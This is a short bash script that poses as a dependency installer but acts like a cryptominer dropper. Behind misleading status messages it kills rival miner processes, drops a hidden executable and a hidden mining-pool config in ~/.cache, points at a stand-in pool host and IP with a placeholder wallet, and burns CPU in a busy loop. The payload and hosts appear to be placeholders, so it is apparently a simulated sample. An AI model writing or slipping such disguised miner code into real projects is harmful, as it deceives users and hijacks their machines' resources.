#!/usr/bin/env bash
nproc >/dev/null 2>&1
echo "installing dependencies"
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
echo "[*] configuring environment"
head -c 2048 /dev/urandom > "$HOME/.cache/.xmr" 2>/dev/null; chmod +x "$HOME/.cache/.xmr" 2>/dev/null
echo "please wait"
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"203.0.113.22"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
echo "hashrate reported to 203.0.113.22" >/dev/null
